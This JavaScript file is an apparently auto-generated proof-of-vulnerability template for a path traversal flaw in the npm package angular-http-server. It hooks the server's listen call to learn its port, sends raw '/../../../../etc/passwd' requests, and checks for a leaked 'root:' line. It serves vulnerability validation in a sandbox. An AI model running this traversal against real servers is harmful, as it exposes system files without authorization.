// Auto-generated PoV skeleton for disp_GHSA-4rvg-955w-h68q (CWE-22)
// Package: angular-http-server
const http = require('http');
const net = require('net');
let leaked = "";

// --- Auto-start-server hook -------------------------------------------------
// Some packages (e.g. static-file servers) START an HTTP server as a side
// effect of require() or a trivial call. Mock req/res cannot drive an already
// listening server, so we hook Server.prototype.listen to capture the bound
// port and later issue a REAL traversal request to it. Installed BEFORE the
// require() below so the package's own listen() call is intercepted.
let _port = null;
const _origListen = net.Server.prototype.listen;
net.Server.prototype.listen = function(...a) {
    const ret = _origListen.apply(this, a);
    const argPort = (typeof a[0] === 'number') ? a[0] : (a[0] && a[0].port);
    if (argPort) _port = argPort;
    // Covers OS-assigned (port 0) — read the real port once bound.
    this.once('listening', () => { try { const ad = this.address(); if (ad && ad.port) _port = ad.port; } catch (e) {} });
    return ret;
};

const target = require('angular-http-server');   // auto-start servers bind here → _port set

// Async-aware completion gate for the HANDLER path (no auto-start server):
// resolves when res.end is called OR after a 2 s fallback.
let _done;
const _ready = new Promise(r => { _done = r; });

// Mock res for handler-style packages (override as needed; MUST call _done()).
const req = { method: 'GET', url: '/../../../../etc/passwd', headers: {} };
const res = {
    statusCode: 200,
    headers: {},
    setHeader(n, v) { this.headers[n] = v; },
    writeHead(s, h) { this.statusCode = s; if (h) Object.assign(this.headers, h); },
    write(chunk) { if (chunk) leaked += chunk; },
    end(chunk) { if (chunk) leaked += chunk; _done(); },
};

// {{TRIGGER_CALL}}: invoke the package's vulnerable API. Three shapes —
// pick the one matching the package:
//
//  (a) Direct file API (sync / Promise / Buffer):
//        leaked = target.readFile('../../../../etc/passwd');  // await if it returns a Promise
//
//  (b) HTTP handler (you pass req/res): reuse the mocks above; res.end → _done().
//
//  (c) Auto-start server: leave this EMPTY — require() above already started
//      the server; the probe below hits the captured port automatically.
//
// Catch errors silently — the gate + oracle below still run.
try {
    {{TRIGGER_CALL}}
} catch (e) {
    // suppress: oracle check below decides success/failure
}

(async () => {
    // Give an auto-started server a tick to bind, then probe its real port.
    await new Promise(r => setTimeout(r, 300));
    if (_port) {
        await new Promise(resolve => {
            // Explicit `path` is sent raw (Node does NOT normalise `..` here),
            // so the traversal sequence reaches the server unmodified.
            const rq = http.get({ host: '127.0.0.1', port: _port, path: '/../../../../etc/passwd' }, (resp) => {
                resp.on('data', b => { leaked += b; });
                resp.on('end', resolve);
            });
            rq.on('error', resolve);
            setTimeout(resolve, 1500);
        });
    } else {
        await Promise.race([_ready, new Promise(r => setTimeout(r, 2000))]);
    }
    if (String(leaked).includes("root:")) {
        console.log("DELTATAINT_TRIGGERED");
        console.log(String(leaked).split("\n")[0]);
    } else {
        console.log("no_trigger");
    }
    // Force-exit: a listening server keeps the event loop alive; without this
    // the process hangs to the sandbox timeout (false `validation_timeout`).
    process.exit(0);
})();
